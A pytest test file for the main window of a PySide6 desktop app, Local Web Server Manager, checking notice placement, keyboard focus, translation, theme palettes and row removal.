"""The window: what it holds, asks, saves and says (`lwsm.mainwindow`).

One row on its own is `test_projectrow.py`'s.

Headless under QT_QPA_PLATFORM=offscreen (`docs/standards/testing-overrides.md § T6`),
which conftest.py sets when it is unset.
"""

from __future__ import annotations

import dataclasses
import functools
import gc
import json
import logging
import os
import re
import subprocess
import sys
import threading
import types
from collections import Counter
from collections.abc import Callable, Collection, Iterator, Mapping
from pathlib import Path

import pytest
from PySide6.QtCore import (
    QEvent,
    QObject,
    QPoint,
    QRect,
    QSize,
    Qt,
    QTimer,
    QUrl,
    Signal,
)
from PySide6.QtGui import QKeyEvent, QPalette, QShowEvent
from PySide6.QtWidgets import (
    QApplication,
    QDialog,
    QMessageBox,
    QWidget,
    QWidgetItem,
)

from banner import message_of
from core_translator import in_capitals, longer, marked, unmarked
from fake_docker import FakeDocker, container
from lwsm import (
    __version__,
    configfile,
    mainwindow,
    mergetask,
    openlink,
    placement,
    projectrow,
    registry,
    scanner,
    themefile,
    update,
    update_key,
)
from lwsm import controller as controller_module
from lwsm import profile as profile_module
from lwsm.__main__ import build_window
from lwsm.compose import UP
from lwsm.configfile import (
    ConfigFileError,
    ConfigFileNotDurable,
)
from lwsm.controller import (
    RUNNING_STATES,
    ProjectController,
    ProjectStatus,
    wait_for_abandoned_pools,
)
from lwsm.mainwindow import (
    MIN_TARGET_PX,
    LoginSwitch,
    MainWindow,
    login_missed_text,
    stopped_text,
)
from lwsm.message import Message, why
from lwsm.message import shown as drawn
from lwsm.placement import Rect
from lwsm.ports import PortSnapshot, ProbeError
from lwsm.registry import (
    LauncherKind,
    LoadResult,
    ProjectRecord,
    RegistryError,
    RegistryMissing,
)
from lwsm.settings import Settings, SettingsError, SettingsNotDurable
from lwsm.supervisor import ActionOutcome
from lwsm.theme import (
    DEFAULT_THEME,
    FOLLOW_SYSTEM,
    THEMES,
    Theme,
    imported_theme,
)
from lwsm.themedialog import Question
from lwsm.themefile import ThemeStore, read_theme
from lwsm.trust import LauncherUntrusted
from theme_samples import fog, harbour, recoloured, theme_of, write_json
from window_fixtures import (
    BROWSERS,
    FIGURE,
    HOSTILE,
    OUR_PID,
    SOCKET,
    FakeDetected,
    FakePortFinding,
    FakeProbe,
    FakeScanResult,
    ManagingSupervisor,
    _action_text,
    _entries,
    accept_all,
    browser_window,
    build_controller,
    changed_pixels,
    focus_by_keyboard,
    record,
    rescan_window,
    row_named,
    rows_of,
    running_with,
    tab_stops,
    two_rows,
    window_for,
    with_browser,
)

pytestmark = [
    pytest.mark.gui,
    pytest.mark.usefixtures("holders_are_the_projects_own_service"),
]


# --- LWSM-1345, LWSM-1579: window-level feedback, in a fixed strip -----------


def _noticed_window(qtbot, built) -> MainWindow:
    """Two rows and an AppImage's update context, shown, so both notices can
    appear beside rows that could be pushed."""
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    updates = mainwindow.UpdateContext(
        appimage="/apps/LocalWebServerManager.AppImage",
        installed=(0, 5, 1),
        check_on_start=False,
        skipped=None,
        save_skip=[].append,
    )
    window = MainWindow(controller, Theme.default(), [], updates=updates)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    with qtbot.waitExposed(window):
        window.show()
    return window


def _settled_layout(window: MainWindow) -> list:
    """Where the window's fixed parts are, once Qt has laid out any change."""
    QApplication.processEvents()
    first_row = window._ordered_rows()[0]
    return [window.size()] + [
        (widget.mapTo(window, QPoint(0, 0)), widget.size())
        for widget in (window._filter, window._scroll, first_row)
    ]


def test_a_notice_coming_or_going_moves_nothing(qtbot, built, release_key) -> None:
    """The user, 2026-11-18: nothing in the window moves when a notice comes
    or goes; only a change of window size may move things. The two banners
    that sat above the list pushed every row down by one banner each."""
    window = _noticed_window(qtbot, built)
    before = _settled_layout(window)

    window.set_status_message("Saved")
    assert _settled_layout(window) == before, "a message moved the window's parts"
    _offer(window, (0, 6, 0))
    assert _settled_layout(window) == before, "an update offer moved them"
    window.set_status_message(" ".join(["long"] * 400))
    assert _settled_layout(window) == before, "a long message moved them"
    window.set_status_message("")
    window._skip_update((0, 6, 0))
    assert _settled_layout(window) == before, "clearing the notices moved them"


def test_notices_show_in_a_strip_below_the_list(qtbot, built, release_key) -> None:
    """Below the list and the log panel, at the foot of the window (the user,
    2026-11-18, replacing the 2026-10-01 banner above the list). Empty, it
    says so rather than reading as a layout gap. No status bar: the strip is
    the one notice channel.
    """
    from PySide6.QtWidgets import QStatusBar

    window = _noticed_window(qtbot, built)
    assert window._no_notices.isVisibleTo(window)
    assert window._no_notices.text() == "No notifications."
    assert message_of(window) == ""

    window.set_status_message("The text size cannot be changed on this desktop")

    assert message_of(window) == "The text size cannot be changed on this desktop"
    assert not window._no_notices.isVisibleTo(window)
    QApplication.processEvents()
    strip_top = window._notices.mapTo(window, QPoint(0, 0)).y()
    list_bottom = window._scroll.mapTo(window, QPoint(0, window._scroll.height())).y()
    assert strip_top >= list_bottom, "the strip is not below the list"
    outer = window._outer
    assert outer.indexOf(window._notices) > outer.indexOf(window._log_panel), (
        "the strip is not below the log panel"
    )
    assert window.findChild(QStatusBar) is None, "a status bar was still built"

    window.set_status_message("")
    assert window._no_notices.isVisibleTo(window)


@pytest.mark.parametrize("percent", [100, 200])
def test_two_notices_fit_and_a_long_one_scrolls_inside_the_strip(
    qtbot, built, release_key, percent
) -> None:
    """Room for two one-line notices at any text size; more scrolls inside the
    strip, whose height a message never changes (the user, 2026-11-18). At
    200 % the strip is re-measured, since a text-size change is the user
    changing the window."""
    window = _noticed_window(qtbot, built)
    window.set_text_scale(percent, remember=False)
    QApplication.processEvents()
    height = window._notices.height()
    bar = window._notice_scroll.verticalScrollBar()

    window.set_status_message("Saved")
    _offer(window, (0, 6, 0))
    QApplication.processEvents()
    assert bar.maximum() == 0, (
        f"two one-line notices overflow the strip by {bar.maximum()} px at {percent} %"
    )

    window.set_status_message(" ".join(["long"] * 400))
    # Qt lays wrapped text out over two event passes; the app's loop runs both
    # at once. Never settling is the clipped case. The bar must show, too, or
    # nothing tells the user the message goes on.
    qtbot.waitUntil(lambda: bar.maximum() > 0 and bar.isVisible(), timeout=1000)
    assert window._notices.height() == height


def test_a_new_message_is_scrolled_into_view(qtbot, built, release_key) -> None:
    """LWSM-1640 (16.6). The message is the strip's first notice, so after
    scrolling down through a long one the next came in out of sight. A change of
    language is no new message and leaves the reader where they are."""
    window = _noticed_window(qtbot, built)
    bar = window._notice_scroll.verticalScrollBar()
    window.set_status_message(" ".join(["long"] * 400))
    qtbot.waitUntil(lambda: bar.maximum() > 0, timeout=1000)
    bar.setValue(bar.maximum())

    window.changeEvent(QEvent(QEvent.Type.LanguageChange))
    assert bar.value() > 0

    window.set_status_message(" ".join(["next"] * 400))
    assert bar.value() == 0


def test_the_strips_buttons_come_last_in_tab_order(qtbot, built, release_key) -> None:
    """`testing-overrides.md § T8`: tab order follows visual order. Rows join
    the focus chain after the window is built, so a strip at the foot of the
    window is reached before the rows above it unless it is placed."""
    window = _noticed_window(qtbot, built)
    window.set_status_message("Saved")
    _offer(window, (0, 6, 0))
    QApplication.processEvents()

    stops = tab_stops(window)

    assert stops[-2:] == [window._banner_dismiss, window._update_banner_open], [
        stop.accessibleName() or type(stop).__name__ for stop in stops
    ]


def test_the_banner_draws_markup_as_text(qtbot, built) -> None:
    """A message carries names from hand-edited files and scanned folders.
    The status bar drew markup literally (LWSM-1005 spec, measured); a
    `QLabel` defaults to `AutoText` and would render it, so a project name
    could restyle or forge the message. Measured by width rather than by
    the format property: drawn literally, `<b>bold</b>` is far wider than
    `bold`; rendered, the two are about the same.
    """
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    label = window._banner_text

    window.set_status_message("bold")
    plain = label.sizeHint().width()
    window.set_status_message("<b>bold</b>")
    marked = label.sizeHint().width()

    assert marked > plain * 2, (
        f"'<b>bold</b>' is {marked} px against {plain} px for 'bold': the "
        "banner rendered the markup instead of showing it"
    )


def test_dismiss_hides_the_banner_and_an_empty_message_shows_none(qtbot, built) -> None:
    """Dismissable, as the user asked: the message stays until it is dismissed
    or replaced, rather than timing out while a magnifier is elsewhere."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    assert message_of(window) == "", "a banner showed before any message"

    window.set_status_message("Saved")
    assert window._banner_dismiss.accessibleName() == "Dismiss message"
    qtbot.mouseClick(window._banner_dismiss, Qt.MouseButton.LeftButton)
    assert message_of(window) == ""

    window.set_status_message("Saved")
    window.set_status_message("")
    assert message_of(window) == ""


@pytest.mark.parametrize("other_notice", [True, False], ids=["offer-shown", "alone"])
def test_a_notice_going_keeps_focus_in_the_strip(
    qtbot, built, release_key, other_notice
) -> None:
    """review-code 2026-11-18 L01-H1. Hiding the focused Dismiss let Qt move
    focus on through the chain, and the strip is last in it, so focus wrapped
    to the filter box at the top of the window: a jump across the screen
    under the user's magnifier on every dismiss. Focus stays in the strip:
    the other notice's button, else the strip itself.
    """
    window = _noticed_window(qtbot, built)
    with qtbot.waitActive(window):
        window.activateWindow()
    if other_notice:
        _offer(window, (0, 6, 0))
    window.set_status_message("Saved")
    window._banner_dismiss.setFocus()
    assert window._banner_dismiss.hasFocus()

    qtbot.keyClick(window._banner_dismiss, Qt.Key.Key_Space)

    assert message_of(window) == ""
    expected = window._update_banner_open if other_notice else window._notice_scroll
    assert window.focusWidget() is expected, window.focusWidget()


def test_the_focused_dismiss_stays_in_view_beside_a_long_message(
    qtbot, built, release_key
) -> None:
    """LWSM-1672 (16.7). It stood halfway down the text, below what is shown."""
    window = _noticed_window(qtbot, built)
    with qtbot.waitActive(window):
        window.activateWindow()
    window.set_status_message("Saved")
    window._banner_dismiss.setFocus()

    window.set_status_message("\n".join(["a long message"] * 12))
    # The layout takes more than one round of events.
    bar = window._notice_scroll.verticalScrollBar()
    qtbot.waitUntil(lambda: bar.maximum() > 0, timeout=3000)

    button = window._banner_dismiss
    assert button.hasFocus()
    assert button.visibleRegion().boundingRect() == button.rect()


def test_the_offer_going_keeps_focus_in_the_strip(qtbot, built, release_key) -> None:
    """The offer's row hides on Skip or install while What's new is still the
    window's focus widget (L01-H1's second path); focus moves to the message's
    Dismiss beside it, not wherever Qt would wrap to."""
    window = _noticed_window(qtbot, built)
    with qtbot.waitActive(window):
        window.activateWindow()
    window.set_status_message("Saved")
    _offer(window, (0, 6, 0))
    window._update_banner_open.setFocus()

    window._skip_update((0, 6, 0))

    assert window._update_banner.isHidden()
    assert window.focusWidget() is window._banner_dismiss, window.focusWidget()


def test_the_strip_is_a_named_stop_with_a_visible_ring(
    qtbot, built, release_key
) -> None:
    """review-code 2026-11-18 L01-M1. The strip's scroller is a tab stop, and
    the place focus lands when the last notice goes, so it needs a name
    (`§ O8` clause 1) and a ring a magnifier can see (clause 2). Asserted by
    rendering, as `test_focus_is_visible_not_merely_held` is: a frameless
    scroll area held focus and painted nothing."""
    window = _noticed_window(qtbot, built)
    with qtbot.waitActive(window):
        window.activateWindow()
    strip = window._notice_scroll
    assert strip.accessibleName() == "Notifications"

    strip.clearFocus()
    unfocused = strip.grab().toImage()
    focus_by_keyboard(qtbot, strip)
    focused = strip.grab().toImage()

    perimeter = 2 * (strip.width() + strip.height())
    assert changed_pixels(unfocused, focused) > perimeter, (
        "the strip shows no ring when the keyboard reaches it"
    )


# --- LWSM-1071: the AT tree is the surface a screen reader walks --------------


def ink_colours(label) -> Counter[str]:
    """The colours a label's *text* contributes, counted, background excluded.

    Two steps, and both were forced by a version of this that could not fail:

    - **Antialiasing is turned off first.** With it on, a one-character label
      rendered 0 pixels of a pure `#ff00ff` out of 119 and the ink spanned 40
      distinct colours including near-white subpixel fringe.
      `test_the_state_word_is_still_coloured_from_the_theme` records the same
      thing and dodges it by diffing two renders. Off, the ink is exactly one
      colour and the token can be asserted rather than approximated.
    - **The text is blanked and re-rendered to isolate the ink.** A first
      version took the nearest pixel of the whole grab and *passed against the
      unfixed code*, because the label's background was Fusion's light grey,
      which sat nearer a near-white dark-theme token than the black text did.
    """
    from PySide6.QtGui import QColor, QFont

    crisp = QFont(label.font())
    crisp.setStyleStrategy(QFont.StyleStrategy.NoAntialias)
    label.setFont(crisp)

    text = label.text()
    with_text = label.grab().toImage()
    label.setText("")
    without_text = label.grab().toImage()
    label.setText(text)
    return Counter(
        QColor(with_text.pixel(x, y)).name()
        for y in range(with_text.height())
        for x in range(with_text.width())
        if with_text.pixel(x, y) != without_text.pixel(x, y)
    )


def test_the_theme_reaches_the_cells_not_only_the_window(qtbot, built) -> None:
    """INV-24 — a palette set on the window reached the window and nothing in it.

    `setStyleSheet` installs `QStyleSheetStyle`, which re-resolves every
    descendant's palette from the **application** palette and discards the one
    just set on the widget. Verified on live widgets before the fix: `window`
    carried `WindowText=#1b1b1f` while `centralWidget`, the row and the name and
    port labels all carried Fusion's `#000000`.

    The light default hides it, which is why it survived three reviews: Fusion's
    black is *darker* than the `text` token, so contrast is accidentally better.
    A dark theme makes it visible at once — name and port rendered at 1.25:1 and
    1.27:1 against § T8's 4.5:1 floor, i.e. invisible, for a primary user who is
    partially sighted. So this test uses a dark theme, deliberately: under the
    default palette it cannot fail.

    Measured on 2026-08-07: the name cell's ink was **80 pixels of exactly
    `#000000`** before the fix and **80 pixels of exactly `#eef0ff`** after, so
    this asserts the token itself rather than a tolerance.
    """
    from dataclasses import replace

    dark = replace(
        Theme.default(),
        window="#16161a",
        base="#1e1e24",
        alt_base="#26262e",
        text="#eef0ff",
        is_dark=True,
    )
    controller = build_controller(built, [record("aaaa", 5005)], FakeProbe(5005))
    window = MainWindow(controller, dark, [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    with qtbot.waitExposed(window):
        window.show()

    ink = ink_colours(rows_of(window)[0]._name)

    assert ink, "the name cell rendered no text at all"
    assert set(ink) == {dark.text}, (
        f"the name cell's ink is {dict(ink)}, not the theme's text token "
        f"{dark.text} — the palette reached the window and not the cell"
    )


# --- INV-15: a RegistryError opens an empty window, it does not raise ---------


def test_registry_error_opens_an_empty_window(qtbot, built, tmp_path) -> None:
    # build_window rather than main: main blocks in app.exec(), so a test that
    # called it would never return. A file that cannot be parsed, not a missing
    # one: since LWSM-1008 a missing file is the first run, which is not an
    # error and shows none.
    projects = tmp_path / "projects.json"
    projects.write_text("{ not json", encoding="utf-8")
    window, controller = build_window(projects)
    built.append(controller)
    qtbot.addWidget(window)

    assert rows_of(window) == []
    message = message_of(window)
    assert "projects.json" in message, message
    # INV-15 promises the file AND the reason (LWSM-1398).
    assert "not valid JSON" in message, message


def test_a_dense_malformed_file_does_not_flood_the_log_before_the_window(
    qtbot, built, dense_malformed_file, caplog
) -> None:
    """The delivery half of LWSM-1115: the cap must reach `build_window`.

    `build_window` emits one `log.warning` per reason and runs *before*
    `window.show()`, so an unbounded list is not merely a large log — it is that
    many seconds of no window, with nothing on screen to interrupt. Measured at
    the file-size cap before the fix: 524,271 records, 28.7 MB, 8.7 s.

    Asserting the record count as well as the clock, because the count is
    deterministic and the clock is not: a loaded machine can make any wall-time
    bound flaky, so the time here is a smoke bound on the order of magnitude
    (seconds, not tens of seconds) and the count is the real assertion.
    """
    import logging
    import time

    with caplog.at_level(logging.WARNING, logger="lwsm"):
        start = time.perf_counter()
        window, controller = build_window(dense_malformed_file)
        elapsed = time.perf_counter() - start
    built.append(controller)
    qtbot.addWidget(window)

    notices = [r for r in caplog.records if "project list:" in r.getMessage()]
    assert len(notices) <= 101, f"{len(notices):,} log records for one bad file"
    assert elapsed < 5.0, f"build_window took {elapsed:.1f} s before showing a window"


def test_notices_reach_the_status_bar(qtbot, built, tmp_path) -> None:
    import json

    path = tmp_path / "projects.json"
    path.write_text(
        json.dumps(
            {
                "schema_version": 1,
                "projects": [
                    {"path": "relative", "name": "bad-one"},
                    {"path": "also-relative", "name": "bad-two"},
                    {"path": "/srv/ok", "name": "ok", "port": 5005},
                ],
            }
        ),
        encoding="utf-8",
    )
    window, controller = build_window(path)
    built.append(controller)
    qtbot.addWidget(window)

    message = message_of(window)
    assert "bad-one" in message, message
    assert "(+1 more)" in message, message
    assert len(rows_of(window)) == 1, "the good record still renders"


# --- LWSM-1082: the low-severity tail ------------------------------------------


class ShrinkingController:
    """Stands in for LWSM-1008's rescan: the record list can lose an entry."""

    def __init__(
        self, controller: ProjectController, keep_from: int | None = None
    ) -> None:
        """`drop` removes every row, or every row before `keep_from`."""
        self._controller = controller
        self.drop = False
        self._keep_from = keep_from

    def rows(self):
        rows = self._controller.rows()
        if not self.drop:
            return rows
        return [] if self._keep_from is None else rows[self._keep_from :]

    def __getattr__(self, item):
        return getattr(self._controller, item)


def test_a_removed_project_loses_its_row(qtbot, built) -> None:
    """`_sync_rows` only ever added. A project dropped from the list lingered
    showing its last observed state, which `§ O5` forbids.

    Asserts the widget is gone from the SCREEN, not from `_rows`. Reading the
    dict is satisfied by the `pop()` alone: deleting both `removeWidget` and
    `deleteLater` left the previous shape of this test green (LWSM-1106).
    """
    controller = build_controller(built, [record("a", 5005)], FakeProbe(5005))
    shrinking = ShrinkingController(controller)
    window = MainWindow(shrinking, Theme.default(), [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    assert len(rows_of(window)) == 1
    widget = rows_of(window)[0]
    with qtbot.waitExposed(window):
        window.show()

    shrinking.drop = True
    window._sync_rows()

    assert rows_of(window) == [], "the row outlived the project"
    # `QLayout.removeWidget` neither hides nor reparents, and `deleteLater`
    # only lands on a DeferredDelete pass — so the widget was still visible,
    # still parented and still occupying its rectangle after processEvents().
    assert not widget.isVisible(), "the removed row is still on screen"
    assert widget.parent() is None, "the removed row is still in the window"


def test_a_removed_row_does_not_overlap_the_row_that_replaces_it(qtbot, built) -> None:
    """The surviving row moves up INTO the removed row's rectangle.

    Verified with two rows, dropping the first: the removed row stayed at
    `QRect(9, 9, 182, 37)` and the survivor moved into it, so the two
    geometries intersected. Sub-frame in production because the loop spins
    before the next paint — but that is an undocumented dependence on Qt's
    delete ordering, and one `setParent(None)` removes it (LWSM-1106).
    """
    controller = build_controller(
        built, [record("a", 5005), record("b", 5006)], FakeProbe(5005)
    )
    # Drops the FIRST row, so the survivor moves up into its rectangle.
    shrinking = ShrinkingController(controller, keep_from=1)
    window = MainWindow(shrinking, Theme.default(), [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    assert len(rows_of(window)) == 2
    removed = rows_of(window)[0]
    with qtbot.waitExposed(window):
        window.show()
    vacated = removed.geometry()

    shrinking.drop = True
    window._sync_rows()
    # `activate()` rather than a loop spin: the re-layout has to have happened
    # for the survivor to have moved, but spinning would run the
    # DeferredDelete pass and destroy the very widget under test.
    window._rows_layout.activate()
    survivor = rows_of(window)[0]

    # The precondition, asserted rather than assumed: the survivor really does
    # move into the space the removed row held, so a row left visible and
    # parented is drawn on top of it. Without this, the two assertions below
    # could pass in a layout where nothing ever moved.
    assert survivor.geometry().intersects(vacated), (
        f"the survivor at {survivor.geometry()} did not move into the vacated "
        f"{vacated} — this test is no longer exercising the overlap"
    )
    # Not a rect comparison: once unparented, the removed widget keeps its old
    # rectangle in its own coordinate space, so comparing the two says nothing.
    # Hidden and unparented is what makes it undrawable in this window.
    assert not removed.isVisible(), "the removed row is still on screen"
    assert removed.parent() is None, "the removed row is still in the window"


# --- LWSM-1081: the strings are reachable by a translator ----------------------


def test_the_title_bar_carries_the_version(qtbot, built) -> None:
    """LWSM-1186: the title names the running version.

    Asserted against `__version__` rather than against a literal. The first
    release bumps that constant, and a test pinned to `0.0.0` would redden CI
    on the release commit rather than on a defect.

    This test deliberately does NOT send `LanguageChange` and assert the title
    again. It was drafted that way, and the mutation run showed that assertion
    was vacuous: with no translator installed a retranslate rebuilds the same
    string, so it held whether or not `changeEvent` touched the title at all —
    deleting that `setWindowTitle` left it green. What pins the version across
    a retranslate is `test_a_translator_installed_later_reaches_an_existing_row`,
    whose uppercasing translator makes the two titles differ; that mutant dies
    there.
    """
    window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
    assert window.windowTitle() == f"Local Web Server Manager {__version__}"


def test_every_visible_string_goes_through_a_translator(qtbot, built) -> None:
    """`grep` for `.tr(` and `QCoreApplication.translate` across src/ returned
    zero hits, against `~/.claude/standards/languages/qt.md` § Idioms.

    Asserted by installing a translator and reading the rendered text, not by
    grepping for the call — a wrapper that is never consulted looks identical
    to one that is.
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
        row = rows_of(window)[0]

        assert row._state.text() == "UNKNOWN"
        assert row._port.text() == "NO PORT"
        assert window.windowTitle() == f"LOCAL WEB SERVER MANAGER {__version__}"

        with_port, _ = window_for(qtbot, built, [record("b", 5005)], FakeProbe(5005))
        # The number is interpolated into the translated string, not appended
        # to it — a translator must be able to move it.
        assert rows_of(with_port)[0]._port.text() == "PORT 5005\n(CONFIRMED)"
    finally:
        app.removeTranslator(translator)


def test_a_translator_installed_later_reaches_an_existing_row(qtbot, built) -> None:
    """§ 4.4's stated reason for translating at call time was untrue as written.

    There was no `LanguageChange` branch, and LWSM-1076's equality guard
    suppresses the only path that would re-render — so a row built *before* the
    translator rendered untranslated forever while one built after rendered
    translated. Every existing translator test installs first and so cannot see
    it (LWSM-1107).
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    from PySide6.QtCore import QEvent
    from PySide6.QtWidgets import QApplication

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    assert row._state.text() == "running", "precondition: built untranslated"

    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        # The event is delivered by hand, and that is a real limit on what this
        # test proves. Measured against the pinned PySide6 6.11.1: with the
        # event loop running and the window the only registered top-level
        # widget, `installTranslator` returned True and Qt still did **not**
        # post `LanguageChange` to it — while a bare `QMainWindow` in the same
        # shape did receive it. So this pins the handler, which is the half
        # this project owns; it does not pin Qt's broadcast.
        #
        # No user-visible impact in P02, which has no language switcher. A
        # switcher (LWSM-1032's neighbourhood) installs the translator itself
        # and can send this same event, so the mechanism is what it needs.
        QApplication.sendEvent(window, QEvent(QEvent.Type.LanguageChange))

        assert row._state.text() == "RUNNING", (
            "a row built before the translator was installed never retranslated"
        )
        assert row._port.text() == "PORT 5005\n(CONFIRMED)"
        assert "HIGH CONTRAST (DARK)" in theme_entries(window)
        assert window.windowTitle() == f"LOCAL WEB SERVER MANAGER {__version__}"
        # The announcement must follow the words a listener actually hears.
        assert row.accessibleName() == "RUNNING, PORT 5005 (CONFIRMED), NAMED a"
    finally:
        app.removeTranslator(translator)


def test_the_status_bar_summary_is_translatable(qtbot, built) -> None:
    """`f" (+{len(notices) - 1} more)"` was built with an f-string and never
    reached a translator, so the banner read the same in every language —
    against § 4.4's "**every** user-visible string in this file" (LWSM-1107).
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window = MainWindow(
            build_controller(built, [record("a", 5005)], FakeProbe(5005)),
            Theme.default(),
            ["first notice", "second notice", "third notice"],
        )
        qtbot.addWidget(window)
        assert "MORE" in message_of(window), message_of(window)
    finally:
        app.removeTranslator(translator)


def test_a_translator_can_reorder_the_notice_count(qtbot, built) -> None:
    """LWSM-1531 point 1. The count was a fragment glued after the first
    notice, so a translation could not put it first or inflect it. One template
    holds both, so the translator owns the whole sentence. Dies on going back
    to a fragment, which this translator never sees."""
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Reorder(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return "<%2 more> %1" if sourceText == "%1 (+%2 more)" else ""

        def isEmpty(self) -> bool:
            return False

    translator = Reorder()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window = MainWindow(
            build_controller(built, [record("a", 5005)], FakeProbe(5005)),
            Theme.default(),
            ["first notice", "second notice", "third notice"],
        )
        qtbot.addWidget(window)
        assert message_of(window) == "<2 more> first notice", message_of(window)
    finally:
        app.removeTranslator(translator)


def test_a_translation_that_widens_a_column_also_widens_the_floor(
    qtbot, built, big_screen
) -> None:
    """The other arm of LWSM-1200, and a mutant proved it unmeasured.

    Deleting the re-floor from the `FontChange` branch reddened the suite;
    deleting it from `LanguageChange` did not, though the reason the floor has
    to follow is the same — a translated button label is a wider column, and
    `apply_column_widths` then makes that width fixed.

    The event is sent by hand rather than by installing a translator and
    waiting: `installTranslator` only broadcasts once the event loop is
    running, and `CLAUDE.md` records that even then Qt did not post it to
    `MainWindow`. So this proves the window's own handling, which is what the
    mutant was about.
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    class Padding(QTranslator):
        """Every string comes back longer, the way a real language can."""

        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText + "MMMMMMMM"

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    before = window.minimumWidth()

    translator = Padding()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window.changeEvent(QEvent(QEvent.Type.LanguageChange))
        # The floor is deferred to a zero-timer, because the layout's size
        # hint is not recomputed until its posted LayoutRequest is delivered.
        qtbot.waitUntil(lambda: window.minimumWidth() > before, timeout=2000)

        assert window.minimumWidth() > before, (
            f"the columns grew for the translation and the floor stayed at "
            f"{before} px, so the window can still be dragged narrower than "
            "its own content"
        )
    finally:
        app.removeTranslator(translator)


def test_every_translated_string_uses_one_context(qtbot, built) -> None:
    """§ 4.4: one context for the whole file, so a translator has one place to
    look. `self.tr("Local Web Server Manager")` resolved under `"MainWindow"`,
    not the `_TR_CONTEXT = "ProjectRow"` the file declares (LWSM-1107)."""
    from PySide6.QtCore import QCoreApplication, QTranslator

    seen: list[str] = []

    class Recording(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            seen.append(context)
            return sourceText

    translator = Recording()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    finally:
        app.removeTranslator(translator)

    assert seen, "no string was routed through a translator at all"
    # The literal, not a constant: LWSM-1304 removed `_TR_CONTEXT` because
    # lupdate cannot see through it. This test is now what holds the rule.
    # "Core" is the core modules' own sentences and labels, drawn by `shown()`
    # (LWSM-1478); the high-contrast themes' labels are the ones built here.
    assert set(seen) == {"ProjectRow", "Core"}, sorted(set(seen))


def test_a_broken_translation_of_a_save_failure_is_shown_not_raised(
    qtbot, built, app_font
) -> None:
    """The two save-failure messages sit inside `except` blocks whose whole job
    is to keep an unwritable settings file from taking the window down.

    Written with `str.format`, a translation that renamed the placeholder raised
    `KeyError` back out of the handler, so the handled failure became LWSM-1082's
    crash by another route (LWSM-1176). `str.replace` cannot raise whatever comes
    back, and the test asserts the message rather than the absence of an
    exception: PySide6 swallows one raised in a slot it invoked, so a `trigger()`
    that died silently leaves the banner empty instead.
    """
    from PySide6.QtCore import QCoreApplication, QTranslator

    broken = "Impossible : {raison}"  # every placeholder renamed

    class Broken(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return broken

    def refuse(_value) -> None:
        raise SettingsError("nowhere to write")

    translator = Broken()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window, _ = scaled_window(
            qtbot, built, save_text_scale=refuse, save_theme=refuse
        )

        window._text_size_actions[200].trigger()
        assert message_of(window) == broken

        window.set_status_message("")
        window.set_theme("emerald")
        assert message_of(window) == broken
    finally:
        app.removeTranslator(translator)


# --- LWSM-1113: the palette is applied, not merely built ----------------------


def test_the_window_carries_the_theme_palette(qtbot, built) -> None:
    """`to_palette()` has to reach a widget, and nothing checked that it did.

    `tests/test_theme.py::test_every_palette_role_carries_its_token` asserts the
    returned `QPalette` **object** — so deleting
    `self.setPalette(theme.to_palette())` from `MainWindow.__init__` left all
    150 tests green, twice over (LWSM-1113). The palette was built correctly and
    thrown away, and the only test that could have noticed was looking at the
    wrong end of the call.

    Scope is the window's own palette. It used to carry a note here saying the
    theme "does not in fact reach the window's descendants" — true when it was
    written and **false since LWSM-1118**, which is why it is rewritten rather
    than left standing: a comment stating a fixed defect as current fact is the
    LWSM-1108 class of error, and this project has already had to clear one
    round of those.

    The window now inherits the palette from the application rather than having
    it set directly, so this and
    `test_the_theme_reaches_the_cells_not_only_the_window` redden on the same
    mutation. They are still separate: this one fails if the theme reaches
    nothing at all, that one fails if it reaches the frame and stops there —
    which is exactly the state that survived three reviews.
    """
    from PySide6.QtGui import QColor, QPalette

    theme = Theme.default()
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))

    actual = window.palette().color(QPalette.ColorRole.WindowText)
    assert actual == QColor(theme.text), (
        f"the window's WindowText is {actual.name()}, not the theme's "
        f"{theme.text} — to_palette() was built and never applied"
    )


# --- LWSM-1131 § 4.4: the Rescan seam ----------------------------------------


def run_rescan(qtbot, window: MainWindow) -> None:
    """Click Rescan and wait for the worker, never sleeping for a duration."""
    window._rescan_button.click()
